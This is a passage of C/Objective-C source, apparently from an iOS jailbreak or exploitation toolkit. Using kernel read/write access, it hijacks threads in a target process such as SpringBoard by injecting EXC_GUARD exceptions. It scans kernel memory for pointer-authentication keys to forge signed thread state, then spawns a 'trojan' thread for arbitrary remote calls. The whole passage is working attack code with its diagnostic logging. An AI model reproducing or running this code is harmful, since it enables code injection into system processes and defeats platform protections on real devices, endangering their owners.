    uint8_t *buf = (uint8_t *)malloc(size);
    if (!buf) {
        return;
    }

    if (!remote_read(remoteAddr, buf, size)) {
        printf("[%s:%d] remote_read failed at 0x%llx\n", __FUNCTION__, __LINE__, (unsigned long long)remoteAddr);
        free(buf);
        return;
    }

    char ascii[17];
    ascii[16] = '\0';
    for (size_t i = 0; i < size; ++i) {
        if ((i % 16) == 0)
            printf("[0x%016llx+0x%03zx] ", (unsigned long long)remoteAddr, i);

        printf("%02X ", buf[i]);
        ascii[i % 16] = (buf[i] >= ' ' && buf[i] <= '~') ? buf[i] : '.';

        if ((i + 1) % 8 == 0 || i + 1 == size) {
            printf(" ");
            if ((i + 1) % 16 == 0) {
                printf("|  %s \n", ascii);
            } else if (i + 1 == size) {
                ascii[(i + 1) % 16] = '\0';
                if ((i + 1) % 16 <= 8) printf(" ");
                for (size_t j = (i + 1) % 16; j < 16; ++j)
                    printf("   ");
                printf("|  %s \n", ascii);
            }
        }
    }

    free(buf);
}

bool remote_write(uint64_t dst, const void *src, uint64_t size)
{
    pthread_once(&g_universal_ipc_mutex_once, init_universal_mutex);
    pthread_mutex_lock(&g_universal_ipc_mutex);
    bool res = remote_write_internal(dst, src, size);
    pthread_mutex_unlock(&g_universal_ipc_mutex);
    return res;
}

bool remote_write_internal(uint64_t dst, const void *src, uint64_t size)
{
    if (g_RC_vphoneBridge)
        return rc_vphone_bridge_write(dst, src, size);

    if (!src || !dst || !size) return false;

    uint64_t srcAddr = (uint64_t)(uintptr_t)src;
    uint64_t until   = dst + size;

    while (dst < until) {
        uint64_t remaining = until - dst;
        uint64_t offs      = dst & PAGE_MASK;
        uint64_t roundUp   = (dst + PAGE_SIZE) & ~PAGE_MASK;
        uint64_t copyCount = (roundUp - dst < remaining) ? (roundUp - dst) : remaining;
        uint64_t pageAddr  = dst & ~PAGE_MASK;

        struct VMShmem *page = get_shmem_for_page(pageAddr);
        if (!page) {
            printf("[%s:%d] remote_write failed: unable to find remote page\n", __FUNCTION__, __LINE__);
            return false;
        }

        memcpy((void *)(uintptr_t)(page->localAddress + offs), (const void *)(uintptr_t)srcAddr, (size_t)copyCount);
        dst     += copyCount;
        srcAddr += copyCount;
    }
    return true;
}

bool remote_write64(uint64_t dst, uint64_t val)
{
    return remote_write(dst, &val, sizeof(val));
}

bool remote_writeStr(uint64_t dst, const char *str)
{
    if (!str) return false;

    size_t len = strlen(str) + 1;
    return remote_write(dst, str, len);
}

uint64_t remote_call_trojan_mem(void)
{
    return g_RC_trojanMem;
}

uint64_t retry_first_thread(bool useMigFilterBypass) {
    if (useMigFilterBypass)
        mig_bypass_pause();

    sleep(1);

    if (useMigFilterBypass)
        mig_bypass_resume();

    return gBlackSwordIOSBelow17
        ? kread64(g_RC_taskAddr + 0x58)
        : kread64(g_RC_taskAddr + off_task_threads_next);
}

// NOTE: Do not run this function while "attaching xcode" on iOS 18+, it will make device unstable.
int init_remote_call(const char* process, bool useMigFilterBypass) {
    clear_remote_shmem_cache();
    remote_call_note_init_failure(RemoteCallInitFailureNone, 0);
    g_RC_vphoneBridge = false;

    if (cofi_vphone_debug_build() &&
        process && strcmp(process, "SpringBoard") == 0) {
        if (rc_vphone_bridge_ping()) {
            g_RC_vphoneBridge = true;
            g_RC_success = true;
            g_RC_creatingExtraThread = true;
            g_RC_pid = (int)rc_vphone_bridge_call(2, 0, "getpid",
                                                  0, 0, 0, 0, 0, 0, 0, 0);
            if (g_RC_pid <= 0) g_RC_pid = 1;
            printf("[VPHONE-BRIDGE] using SpringBoard bridge pid=%d\n", g_RC_pid);
            return 0;
        }
        printf("[VPHONE-BRIDGE] SpringBoard bridge unavailable; falling back to KRW RemoteCall\n");
    }

    if (!kexploit_krw_ready()) {
        printf("[%s:%d] KRW unavailable; refusing RemoteCall init for %s\n",
               __FUNCTION__, __LINE__, process);
        remote_call_note_init_failure(RemoteCallInitFailureKRWUnavailable, 0);
        return -1;
    }

    uint64_t procAddr;
    if (g_RC_targetProcOverride) {
        procAddr = g_RC_targetProcOverride;
        g_RC_targetProcOverride = 0;
        printf("[%s:%d] using caller-supplied proc override for %s proc=%#llx\n",
               __FUNCTION__, __LINE__, process, procAddr);
    } else {
        procAddr = proc_find_by_name(process);
    }
    if (!procAddr || procAddr == (uint64_t)-1 || !is_kaddr_valid(procAddr + off_proc_p_pid)) {
        printf("[%s:%d] process not found or invalid: %s proc=%#llx\n",
               __FUNCTION__, __LINE__, process, procAddr);
        remote_call_note_init_failure(RemoteCallInitFailureProcessMissing, 0);
        return -1;
    }
    uint32_t targetPid = kread32(procAddr + off_proc_p_pid);
    printf("[RemoteCall] Found %s in kernel (pid=%u) — preparing EXC_GUARD thread hijack.\n", process, targetPid);
    RC_DEBUG("[%s:%d] process: %s, pid: %u\n", __FUNCTION__, __LINE__, process, targetPid);
    g_RC_taskAddr = proc_task(procAddr);
    if (!g_RC_taskAddr || !is_kaddr_valid(g_RC_taskAddr)) {
        printf("[%s:%d] invalid task for process %s proc=%#llx task=%#llx\n",
               __FUNCTION__, __LINE__, process, procAddr, g_RC_taskAddr);
        remote_call_note_init_failure(RemoteCallInitFailureInvalidTask, targetPid);
        return -1;
    }

    uint64_t selfTask = task_self();
    if (!selfTask || !is_kaddr_valid(selfTask)) {
        printf("[%s:%d] invalid self task while preparing %s RemoteCall task=%#llx\n",
               __FUNCTION__, __LINE__, process, selfTask);
        remote_call_note_init_failure(RemoteCallInitFailureInvalidTask, targetPid);
        return -1;
    }
    RC_DEBUG("[%s:%d] targetTask=%#llx selfTask=%#llx\n",
             __FUNCTION__, __LINE__, g_RC_taskAddr, selfTask);

    mach_port_t firstExceptionPort = create_exception_port();
    mach_port_t secondExceptionPort = create_exception_port();

    RC_DEBUG("[%s:%d] firstExceptionPort: 0x%x, secondExceptionPort: 0x%x\n", __FUNCTION__, __LINE__, firstExceptionPort, secondExceptionPort);

    if (!firstExceptionPort || !secondExceptionPort)
    {
        printf("[%s:%d] Couldn't create exception ports\n", __FUNCTION__, __LINE__);
        destroy_exception_port(firstExceptionPort);
        destroy_exception_port(secondExceptionPort);
        remote_call_note_init_failure(RemoteCallInitFailureExceptionPort, targetPid);
        return -1;
    }

    // Make sure the task won't crash after we handle an exception.
    if (disable_excguard_kill(g_RC_taskAddr) != 0) {
        printf("[%s:%d] failed to prepare task_exc_guard for %s task=%#llx\n",
               __FUNCTION__, __LINE__, process, g_RC_taskAddr);
        destroy_exception_port(firstExceptionPort);
        destroy_exception_port(secondExceptionPort);
        remote_call_note_init_failure(RemoteCallInitFailureTaskGuard, targetPid);
        return -1;
    }

    mach_exception_code_t guardCode = 0;
    EXC_GUARD_ENCODE_TYPE(guardCode, GUARD_TYPE_MACH_PORT);
    EXC_GUARD_ENCODE_FLAVOR(guardCode, kGUARD_EXC_INVALID_RIGHT);
    EXC_GUARD_ENCODE_TARGET(guardCode, 0xf503ULL);  // ??? what is 0xf503 value meaning?

    // fix17: exception ports are plain receive rights — ip_kobject is 0 for
    // them; lara uses the port OBJECT address (ipc_port) as the reference.
    uint64_t firstPortAddr = task_get_ipc_port_object(selfTask, firstExceptionPort);
    uint64_t secondPortAddr = task_get_ipc_port_object(selfTask, secondExceptionPort);
    if (!firstPortAddr || !secondPortAddr)
        RC_DEBUG("[%s:%d] exception port objects first=%#llx second=%#llx\n",
                 __FUNCTION__, __LINE__, firstPortAddr, secondPortAddr);

    pthread_t dummyThread = NULL;
    void *dummyFunc = dlsym(RTLD_DEFAULT, "getpid");
    if (!dummyFunc) {
        printf("[%s:%d] dlsym(getpid) failed while preparing dummy thread\n",
               __FUNCTION__, __LINE__);
        destroy_exception_port(firstExceptionPort);
        destroy_exception_port(secondExceptionPort);
        remote_call_note_init_failure(RemoteCallInitFailureLocalThread, targetPid);
        return -1;
    }
    RC_DEBUG("[%s:%d] creating local dummy thread for RemoteCall bootstrap\n",
             __FUNCTION__, __LINE__);
    int dummyErr = pthread_create_suspended_np(&dummyThread, NULL, (void *(*)(void *))dummyFunc, NULL);
    if (dummyErr != 0 || !dummyThread) {
        printf("[%s:%d] pthread_create_suspended_np(dummy) failed err=%d thread=%p\n",
               __FUNCTION__, __LINE__, dummyErr, dummyThread);
        destroy_exception_port(firstExceptionPort);
        destroy_exception_port(secondExceptionPort);
        remote_call_note_init_failure(RemoteCallInitFailureLocalThread, targetPid);
        return -1;
    }
    mach_port_t dummyThreadMach = pthread_mach_thread_np(dummyThread);
    if (!dummyThreadMach) {
        printf("[%s:%d] pthread_mach_thread_np(dummy) returned null\n",
               __FUNCTION__, __LINE__);
        pthread_cancel(dummyThread);
        destroy_exception_port(firstExceptionPort);
        destroy_exception_port(secondExceptionPort);
        remote_call_note_init_failure(RemoteCallInitFailureLocalThread, targetPid);
        return -1;
    }
    RC_DEBUG("[%s:%d] dummyThreadMach=0x%x\n",
             __FUNCTION__, __LINE__, dummyThreadMach);
    uint64_t dummyThreadAddr = task_get_ipc_port_kobject(selfTask, dummyThreadMach);
    if (!is_kaddr_valid(dummyThreadAddr)) {
        printf("[%s:%d] failed to resolve dummy thread kobject mach=0x%x addr=%#llx\n",
               __FUNCTION__, __LINE__, dummyThreadMach, dummyThreadAddr);
        pthread_cancel(dummyThread);
        mach_port_deallocate(mach_task_self_, dummyThreadMach);
        destroy_exception_port(firstExceptionPort);
        destroy_exception_port(secondExceptionPort);
        remote_call_note_init_failure(RemoteCallInitFailureLocalThread, targetPid);
        return -1;
    }
    RC_DEBUG("[%s:%d] dummyThreadAddr=%#llx\n",
             __FUNCTION__, __LINE__, dummyThreadAddr);
    uint64_t dummyThreadTro = kread_ptr(dummyThreadAddr + off_thread_t_tro);
    if (!is_kaddr_valid(dummyThreadTro)) {
        printf("[%s:%d] dummy thread tro invalid %#llx\n",
               __FUNCTION__, __LINE__, dummyThreadTro);
        pthread_cancel(dummyThread);
        mach_port_deallocate(mach_task_self_, dummyThreadMach);
        destroy_exception_port(firstExceptionPort);
        destroy_exception_port(secondExceptionPort);
        remote_call_note_init_failure(RemoteCallInitFailureLocalThread, targetPid);
        return -1;
    }
    RC_DEBUG("[%s:%d] dummyThreadTro=%#llx\n",
             __FUNCTION__, __LINE__, dummyThreadTro);
    mach_port_t threadSelf = mach_thread_self();
    uint64_t selfThreadAddr = task_get_ipc_port_kobject(selfTask, threadSelf);
    if (!is_kaddr_valid(selfThreadAddr)) {
        printf("[%s:%d] failed to resolve self thread kobject mach=0x%x addr=%#llx\n",
               __FUNCTION__, __LINE__, threadSelf, selfThreadAddr);
        pthread_cancel(dummyThread);
        mach_port_deallocate(mach_task_self_, dummyThreadMach);
        mach_port_deallocate(mach_task_self_, threadSelf);
        destroy_exception_port(firstExceptionPort);
        destroy_exception_port(secondExceptionPort);
        remote_call_note_init_failure(RemoteCallInitFailureLocalThread, targetPid);
        return -1;
    }
    uint32_t selfThreadCtid = kread32(selfThreadAddr + off_thread_ctid);
    RC_DEBUG("[%s:%d] selfThreadAddr=%#llx selfThreadCtid=%#x\n",
             __FUNCTION__, __LINE__, selfThreadAddr, selfThreadCtid);
    mach_port_deallocate(mach_task_self_, threadSelf);

    g_RC_creatingExtraThread = true;
    g_RC_firstExceptionPort = firstExceptionPort;
    g_RC_secondExceptionPort = secondExceptionPort;
    g_RC_firstExceptionPortAddr = firstPortAddr;
    g_RC_secondExceptionPortAddr = secondPortAddr;
    g_RC_dummyThread = dummyThread;
    g_RC_dummyThreadMach = dummyThreadMach;
    g_RC_dummyThreadAddr = dummyThreadAddr;
    g_RC_dummyThreadTro = dummyThreadTro;
    g_RC_selfThreadAddr = selfThreadAddr;
    g_RC_selfThreadCtid = selfThreadCtid;

    g_RC_threadList = [NSMutableArray new];

    int targetInjectedThreadCount = 2;
    RC_DEBUG("[%s:%d] Target injected threads: %d\n",
             __FUNCTION__, __LINE__, targetInjectedThreadCount);

    int retryCount = 0;
    int validThreadCount = 0;
    int successThreadCount = 0;
    int triedThreadCount = 0;
#define RC_THREAD_WALK_MAX_TRIES 32
    // xnu-8796 (iOS 16.x): the task-side threads queue HEAD sits at task+0x58
    // (KeepSword lara rc_ios16_task_threads_head_offset, 16-proven); the
    // off_task_threads_next value on 16.x is the THREAD-side queue link (0x350).
    uint64_t firstThread = gBlackSwordIOSBelow17
        ? kread64(g_RC_taskAddr + 0x58)
        : kread64(g_RC_taskAddr + off_task_threads_next);
    if (!firstThread || !is_kaddr_valid(firstThread)) {
        printf("[%s:%d] invalid first thread for process %s task=%#llx firstThread=%#llx\n",
               __FUNCTION__, __LINE__, process, g_RC_taskAddr, firstThread);
        remote_call_note_init_failure(RemoteCallInitFailureNoTargetThreads, targetPid);
        destroy_remote_call();
        return -1;
    }
    uint64_t currThread = firstThread;

    g_RC_trojanThreadAddr = 0;

    if (useMigFilterBypass)
        mig_bypass_resume();

    while (successThreadCount < targetInjectedThreadCount && validThreadCount < 5 && retryCount < 3) {
        uint64_t task = thread_get_task(currThread);
        if (!task) {
            if (!validThreadCount) {
                printf("[%s:%d] failed on getting first thread at all, resetting\n", __FUNCTION__, __LINE__);
                firstThread = retry_first_thread(useMigFilterBypass);
                currThread = firstThread;
                retryCount++;
                continue;
            } else {
                break;
            }
        }

        if (task == g_RC_taskAddr) {
            bool portInstalled = gBlackSwordIOSBelow17
                ? set_exception_port_on_thread_ios16(g_RC_firstExceptionPort, currThread, useMigFilterBypass)
                : set_exception_port_on_thread(g_RC_firstExceptionPort, currThread, useMigFilterBypass);
            if (!portInstalled) {
                printf("[%s:%d] Set exception port on thread:0x%llx failed\n", __FUNCTION__, __LINE__, (unsigned long long)currThread);
                if (!validThreadCount) {
                    printf("[%s:%d] failed on first thread, resetting first thread and currThread\n", __FUNCTION__, __LINE__);
                    firstThread = retry_first_thread(useMigFilterBypass);
                    currThread = firstThread;
                    retryCount++;
                    continue;
                }
            } else {
                // Inject a EXC_GUARD exception on this thread
                if (!inject_guard_exception(currThread, guardCode)) {
                    printf("[%s:%d] Inject EXC_GUARD on thread:0x%llx failed, not injecting\n", __FUNCTION__, __LINE__, (unsigned long long)currThread);
                    triedThreadCount++;
                    if (triedThreadCount >= RC_THREAD_WALK_MAX_TRIES) {
                        printf("[%s:%d] tried %d threads without a successful guard inject, aborting\n",
                               __FUNCTION__, __LINE__, triedThreadCount);
                        break;
                    }
                    uint64_t nextAfterInjectFail = kread64(currThread + off_thread_task_threads_next);
                    if (nextAfterInjectFail && is_kaddr_valid(nextAfterInjectFail) &&
                        !(gBlackSwordIOSBelow17 && nextAfterInjectFail == g_RC_taskAddr + 0x58)) {
                        printf("[%s:%d] advancing to next thread %#llx after guard-inject failure\n",
                               __FUNCTION__, __LINE__, (unsigned long long)nextAfterInjectFail);
                        currThread = nextAfterInjectFail;
                        continue;
                    }
                    if (!validThreadCount) {
                        printf("[%s:%d] failed on first thread and list unusable, resetting first thread and currThread\n", __FUNCTION__, __LINE__);
                        firstThread = retry_first_thread(useMigFilterBypass);
                        currThread = firstThread;
                        retryCount++;
                        continue;
                    }
                } else {
                    if (!g_RC_trojanThreadAddr)
                        g_RC_trojanThreadAddr = currThread;
                    successThreadCount++;
                    [g_RC_threadList addObject:@(currThread)];
                    RC_DEBUG("[%s:%d] Inject EXC_GUARD on thread:0x%llx OK\n", __FUNCTION__, __LINE__, (unsigned long long)currThread);
                }
            }
            validThreadCount++;
            if (successThreadCount >= targetInjectedThreadCount) {
                break;
            }
        } else if (task && !validThreadCount) {
            printf("[%s:%d] Got weird tro on first thread, resetting\n", __FUNCTION__, __LINE__);
            firstThread = retry_first_thread(useMigFilterBypass);
            currThread = firstThread;
            retryCount++;
            continue;
        }

        uint64_t next = kread64(currThread + off_thread_task_threads_next);
        if (!next) {
            if (!validThreadCount) {
                printf("[%s:%d] Got empty next thread. Retry\n", __FUNCTION__, __LINE__);
                firstThread = retry_first_thread(useMigFilterBypass);
                currThread = firstThread;
                retryCount++;
                continue;
            } else {
                printf("[%s:%d] Break because of empty next thread\n", __FUNCTION__, __LINE__);
                break;
            }
        }
    // fix9: on 16.x the task.threads list is circular — the last entry's
    // next points back at the queue HEAD (task+0x58), not NULL. Stop there
    // instead of misreading the head as a thread (lara rc_ios16_is_task_thread_head).
        if (gBlackSwordIOSBelow17 && next == g_RC_taskAddr + 0x58) {
            RC_DEBUG("[%s:%d] reached task threads head — end of 16.x list\n", __FUNCTION__, __LINE__);
            break;
        }
        currThread = next;
    }

    if(useMigFilterBypass)
        mig_bypass_pause();

    RC_DEBUG("[%s:%d] Valid threads: %d\n", __FUNCTION__, __LINE__, validThreadCount);
    RC_DEBUG("[%s:%d] Injected threads: %d\n", __FUNCTION__, __LINE__, successThreadCount);

    if (g_RC_threadList.count == 0) {
        printf("[%s:%d] Exception injection failed. Aborting.\n", __FUNCTION__, __LINE__);
        remote_call_note_init_failure(RemoteCallInitFailureNoTargetThreads, targetPid);
        abandon_remote_call();
        return -1;
    }
    printf("[RemoteCall] EXC_GUARD injected on %lu thread(s) — waiting for trap.\n", (unsigned long)g_RC_threadList.count);

    ExceptionMessage exc;
    int firstExceptionTimeoutMS = g_RC_firstExceptionTimeoutMS > 0 ? g_RC_firstExceptionTimeoutMS : 120000;
    RC_DEBUG("[%s:%d] First exception wait timeout=%dms\n",
             __FUNCTION__, __LINE__, firstExceptionTimeoutMS);
    if(!wait_exception(firstExceptionPort, &exc, firstExceptionTimeoutMS, false)) {
        printf("[%s:%d] Failed to receive first exception within %dms\n",
               __FUNCTION__, __LINE__, firstExceptionTimeoutMS);
        if (gBlackSwordIOSBelow17) rc16_restore_exception_actions();
        for (NSNumber *thread in g_RC_threadList) {
            clear_guard_exception(thread.unsignedLongLongValue);
        }
        remote_call_note_init_failure(RemoteCallInitFailureFirstExceptionTimeout, targetPid);
        abandon_remote_call();
        return -1;
    }

    printf("[RemoteCall] Thread trapped — hijacking execution inside %s.\n", process);
    memcpy(&g_RC_originalState, &exc.threadState, sizeof(arm_thread_state64_internal));

    for (NSNumber *thread in g_RC_threadList) {
        clear_guard_exception(thread.unsignedLongLongValue);
    }
    RC_DEBUG("[%s:%d] Finish clearing EXC_GUARD from all other threads...\n", __FUNCTION__, __LINE__);

    ExceptionMessage exc2;
    int desiredTimeout = 1500;
    while (wait_exception(firstExceptionPort, &exc2, desiredTimeout, false)) {
        reply_with_state(&exc2, &exc2.threadState);
    }

    if (!g_RC_trojanThreadAddr)
        g_RC_trojanThreadAddr = firstThread;

    // BUG-068 PAC calibration: the kernel's get_state already signed this
    // thread's current PC with its own key (plain "pc", or blended if it used
    // the diversifier). If our remote_pac reproduces that exact signature, our
    // key matches the kernel's and the remote call can work. If neither the
    // plain nor the blended signature matches, the key is wrong — resume the
    // original state untouched (no thread corruption, no respring) and abort.
    if (gBlackSwordIOSBelow17 && gIsPACSupported && exc.threadState.__pc) {
        const struct mach_header_64 *mh = (const struct mach_header_64 *)_dyld_get_image_header(0);
        int dbg = 0;
        uint32_t csflags = 0; extern int csops(pid_t, unsigned int, void *, size_t);
        if (csops(getpid(), 0 /*CS_OPS_STATUS*/, &csflags, sizeof(csflags)) != 0) csflags = 0xdeadbeef;
        dbg = (csflags & 0x10000000u) ? 1 : 0; // CS_DEBUGGED (get-task-allow / JIT)
        printf("[diag] slice cpusubtype=0x%x (2=arm64e,0=arm64) debuggable=%d csflags=0x%x (CS_DEBUGGED=0x10000000) pac=%d\n",
               mh ? (unsigned)mh->cpusubtype : 0xffffffffu, dbg, csflags, (int)gIsPACSupported);
        uint64_t realPc = native_strip(exc.threadState.__pc);
        uint64_t diver = (uint64_t)exc.threadState.__flags & __DARWIN_ARM_THREAD_STATE64_USER_DIVERSIFIER_MASK;
        uint64_t discP = ptrauth_string_discriminator_special("pc");
        uint64_t discB = ptrauth_blend_discriminator_wrapper(diver, discP);
        uint64_t sigPlain = remote_pac(g_RC_trojanThreadAddr, realPc, discP);
        uint64_t sigBlend = remote_pac(g_RC_trojanThreadAddr, realPc, discB);
        // Also test the inline pacia in the *current* (BlackSword) thread. If
        // this reproduces the kernel's signature, the user IA key is shared and
        // we can sign directly without the local-thread key-copy gymnastics.
        uint64_t inlPlain = pacia(realPc, discP);
        uint64_t inlBlend = pacia(realPc, discB);
        uint64_t kern = (uint64_t)exc.threadState.__pc;
        bool keyOk = (sigPlain == kern) || (sigBlend == kern) ||
                     (inlPlain == kern) || (inlBlend == kern);
        printf("[rc16] PAC calibrate thread=0x%llx pc=0x%llx kernel=0x%llx plain=0x%llx blend=0x%llx inlPlain=0x%llx inlBlend=0x%llx match=%d flags=0x%x\n",
               g_RC_trojanThreadAddr, realPc, kern, sigPlain, sigBlend,
               inlPlain, inlBlend, keyOk, exc.threadState.__flags);
        if (!keyOk) {
            // BUG-072 universal fallback: on 16.x the kernel signs with the
            // per-process jop_pid key (ml_enable_user_jop_key honored), but the
            // hardcoded offset reads a poison. Scan thread AND task for the key
            // VALUE that reproduces the kernel's own signature, then store it and
            // sign every later call with it — device-independent, no offset table.
            uint64_t fA = 0, fB = 0;
            int fPlain = 0, attempts = 0;
            uint64_t bases[2] = { g_RC_trojanThreadAddr, g_RC_taskAddr };
            uint32_t lo[2] = { 0x100, 0x8 }, hi[2] = { 0x280, 0x200 };
            for (int bi = 0; bi < 2 && !g_RC_pacKeyFound; bi++) {
                uint64_t base = bases[bi];
                if (!base) continue;
                for (uint32_t o = lo[bi]; o <= hi[bi] && !g_RC_pacKeyFound && attempts < 120; o += 8) {
                    uint64_t v = kread64(base + o);
                    if (v == 0 || v == 0xfeedfacefeedfad5ULL || (v >> 40) == 0xffffffULL) continue;
                    uint64_t p = kread64(base + o - 8);
                    uint64_t s;
                    attempts++; s = remote_pac_ex(realPc, discP, p, v);
                    if (s == kern) { fA = p; fB = v; fPlain = 1; g_RC_pacKeyFound = 1; break; }
                    attempts++; s = remote_pac_ex(realPc, discP, v, p);
                    if (s == kern) { fA = v; fB = p; fPlain = 1; g_RC_pacKeyFound = 1; break; }
                    attempts++; s = remote_pac_ex(realPc, discB, p, v);
                    if (s == kern) { fA = p; fB = v; fPlain = 0; g_RC_pacKeyFound = 1; break; }
                    attempts++; s = remote_pac_ex(realPc, discB, v, p);
                    if (s == kern) { fA = v; fB = p; fPlain = 0; g_RC_pacKeyFound = 1; break; }
                }
                if (g_RC_pacKeyFound) {
                    g_RC_pacKeyA = fA; g_RC_pacKeyB = fB;
                    g_RC_plainDisc = fPlain; g_RC_inlineSign = 0;
                    keyOk = true;
                    printf("[rc16] PAC key scan: %s+0x%x plain=%d keyA=0x%llx keyB=0x%llx — proceeding (universal)\n",
                           bi == 0 ? "thread" : "task", 0, fPlain, fA, fB);
                }
            }
        }
        if (!keyOk) {
            printf("[rc16] PAC key mismatch — resuming original state, not touching the thread (no crash)\n");
            reply_with_state(&exc, &exc.threadState);
            remote_call_note_init_failure(RemoteCallInitFailureOther, targetPid);
            // BUG-070: the full abandon_remote_call() here crashed the app right
            // after resuming SpringBoard (the "SpringBoard channel failed" line
            // never printed). Resume cleanly and bail; a dedicated teardown runs
            // on the next init_remote_call.
            g_RC_success = false;
            return -1;
        }
        // Key matches the kernel. Pick the signer (inline pacia vs remote key
        // copy) AND the discriminator form (plain vs blended) that actually
        // reproduced the kernel's signature — the set_state reply uses the same
        // flags, so the same form applies when signing.
        if (!g_RC_pacKeyFound) {
            bool plainMatched = (inlPlain == kern) || (sigPlain == kern);
            bool inlineMatched = (inlPlain == kern) || (inlBlend == kern);
            g_RC_inlineSign = inlineMatched ? 1 : 0;
            g_RC_plainDisc = plainMatched ? 1 : 0;
            printf("[rc16] PAC signer=%s disc=%s — proceeding\n",
                   inlineMatched ? "inline" : "remote_pac", plainMatched ? "plain" : "blend");
        }
    }

    arm_thread_state64_internal newState = exc.threadState;
    sign_state(g_RC_trojanThreadAddr, &newState, FAKE_PC_TROJAN_CREATOR, FAKE_LR_TROJAN_CREATOR);
    reply_with_state(&exc, &newState);

    if (g_RC_originalThreadOnly) {
        g_RC_creatingExtraThread = false;
        g_RC_vmMap = task_get_vm_map(g_RC_taskAddr);
        g_RC_pid = (int)targetPid;
        g_RC_success = true;
        cofi_extmod_zero_for_task(g_RC_taskAddr);
        cofi_extmod_zero_for_task(task_self());
        RC_DEBUG("[%s:%d] Original-thread-only RemoteCall ready; skipping synthetic pthread\n",
             __FUNCTION__, __LINE__);
        return 0;
    }

    uint64_t trojanMemTemp = ((uint64_t)exc.threadState.__sp & 0x7fffffffffULL) - 0x100ULL;
    RC_DEBUG("[%s:%d] trojanMemTemp: 0x%llx\n", __FUNCTION__, __LINE__, trojanMemTemp);
    g_RC_vmMap = task_get_vm_map(g_RC_taskAddr);
    g_RC_success = true;

    uint64_t remoteCrashSigned = remote_pac(g_RC_trojanThreadAddr, FAKE_PC_TROJAN, 0);
    uint64_t bootstrapPid = do_remote_call_temp(100, "getpid", 0, 0, 0, 0, 0, 0, 0, 0); // for testing
    if (!g_RC_success || bootstrapPid == 0) {
        printf("[%s:%d] bootstrap getpid failed before synthetic thread creation\n",
               __FUNCTION__, __LINE__);
        remote_call_note_init_failure(RemoteCallInitFailureOther, targetPid);
        // The PAC key was verified by the calibration above, so restoring the
        // trojan thread to its original PC is safe and keeps SpringBoard alive
        // (BUG-068). The getpid attempt parked the thread at the fake LR marker.
        restore_trojan_thread(&g_RC_originalState);
        abandon_remote_call();
        return -1;
    }

    uint64_t createResult = do_remote_call_temp(100, "pthread_create_suspended_np", trojanMemTemp, 0, remoteCrashSigned, 0, 0, 0, 0, 0);
    if (!g_RC_success || createResult != 0) {
        printf("[%s:%d] pthread_create_suspended_np remote call failed result=%llu\n",
               __FUNCTION__, __LINE__, createResult);
        remote_call_note_init_failure(RemoteCallInitFailureOther, targetPid);
        // Restore the hijacked thread to its original PC so a failed create does
        // not leave SpringBoard parked/faulting (it is often the main thread).
        restore_trojan_thread(&g_RC_originalState);
        abandon_remote_call();
        return -1;
    }

    RC_DEBUG("[%s:%d] trojanMemTemp: 0x%llx\n", __FUNCTION__, __LINE__, trojanMemTemp);
    uint64_t pthreadAddr    = remote_read64(trojanMemTemp);
    RC_DEBUG("[%s:%d] pthreadAddr: 0x%llx\n", __FUNCTION__, __LINE__, pthreadAddr);
    if (!pthreadAddr) {
        printf("[%s:%d] pthread_create_suspended_np did not write a pthread pointer\n",
               __FUNCTION__, __LINE__);
        remote_call_note_init_failure(RemoteCallInitFailureOther, targetPid);
        abandon_remote_call();
        return -1;
    }
    uint64_t callThreadPort = do_remote_call_temp(100, "pthread_mach_thread_np", pthreadAddr, 0, 0, 0, 0, 0, 0, 0);
    RC_DEBUG("[%s:%d] callThreadPort: 0x%llx\n", __FUNCTION__, __LINE__, callThreadPort);
    if (!g_RC_success || !callThreadPort) {
        printf("[%s:%d] pthread_mach_thread_np remote call failed\n",
               __FUNCTION__, __LINE__);
        remote_call_note_init_failure(RemoteCallInitFailureOther, targetPid);
        abandon_remote_call();
        return -1;
    }
    g_RC_callThreadAddr = task_get_ipc_port_kobject(g_RC_taskAddr, (mach_port_t)callThreadPort);
    if (!is_kaddr_valid(g_RC_callThreadAddr)) {
        printf("[%s:%d] failed to resolve synthetic thread kobject port=0x%llx addr=%#llx\n",
               __FUNCTION__, __LINE__, callThreadPort, g_RC_callThreadAddr);
        remote_call_note_init_failure(RemoteCallInitFailureOther, targetPid);
        abandon_remote_call();
        return -1;
    }

    if(useMigFilterBypass)
        mig_bypass_resume();

    if (!set_exception_port_on_thread(secondExceptionPort, g_RC_callThreadAddr, useMigFilterBypass)) {
        printf("[%s:%d] Failed set exc port on new thread, retrying...\n", __FUNCTION__, __LINE__);
        pthread_create_suspended_np(&dummyThread, NULL, (void *(*)(void *))dummyFunc, NULL);
        g_RC_dummyThreadMach = pthread_mach_thread_np(dummyThread);
        g_RC_dummyThreadAddr = task_get_ipc_port_kobject(selfTask, g_RC_dummyThreadMach);
        g_RC_dummyThreadTro  = kread64(g_RC_dummyThreadAddr + off_thread_t_tro);
        sleep(1);
        if (!set_exception_port_on_thread(secondExceptionPort, g_RC_callThreadAddr, useMigFilterBypass)) {
            if(useMigFilterBypass)
                mig_bypass_pause();
            destroy_remote_call();
            return -1;
        }
    }

    if(useMigFilterBypass)
        mig_bypass_pause();

    RC_DEBUG("[%s:%d] All good! Resuming trojan thread...\n", __FUNCTION__, __LINE__);

    uint64_t ret = do_remote_call_temp(100, "thread_resume", callThreadPort, 0, 0, 0, 0, 0, 0, 0);
    if (ret != 0) {
        printf("[%s:%d] Couldn't resume new thread, falling back to original\n", __FUNCTION__, __LINE__);
        g_RC_creatingExtraThread = false;
    }

    if (g_RC_creatingExtraThread) {
        RC_DEBUG("[%s:%d] New thread created, resuming original\n", __FUNCTION__, __LINE__);
        restore_trojan_thread(&g_RC_originalState);
    }
    RC_DEBUG("[%s:%d] Original thread restored\n", __FUNCTION__, __LINE__);

    g_RC_pid = (int)do_remote_call_stable(100, "getpid", 0, 0, 0, 0, 0, 0, 0, 0);
    printf("[RemoteCall] Synthetic call thread live inside %s (pid=%d).\n", process, g_RC_pid);

    g_RC_trojanMem = do_remote_call_stable(1000, "mmap", 0, PAGE_SIZE, VM_PROT_READ | VM_PROT_WRITE, MAP_PRIVATE | MAP_ANON, (uint64_t)-1, 0, 0, 0);

    do_remote_call_stable(100, "memset", g_RC_trojanMem, 0, PAGE_SIZE, 0, 0, 0, 0, 0);

    g_RC_success = true;
    cofi_extmod_zero_for_task(g_RC_taskAddr);
    cofi_extmod_zero_for_task(task_self());
    RC_DEBUG("[%s:%d] Finished successfully\n", __FUNCTION__, __LINE__);

    return 0;
}

int init_remote_call_with_first_exception_timeout(const char* process, bool useMigFilterBypass, int firstExceptionTimeoutMS)
{
    RemoteCallState *state = remote_call_current_state();
    int previousTimeout = state->firstExceptionTimeoutMS;
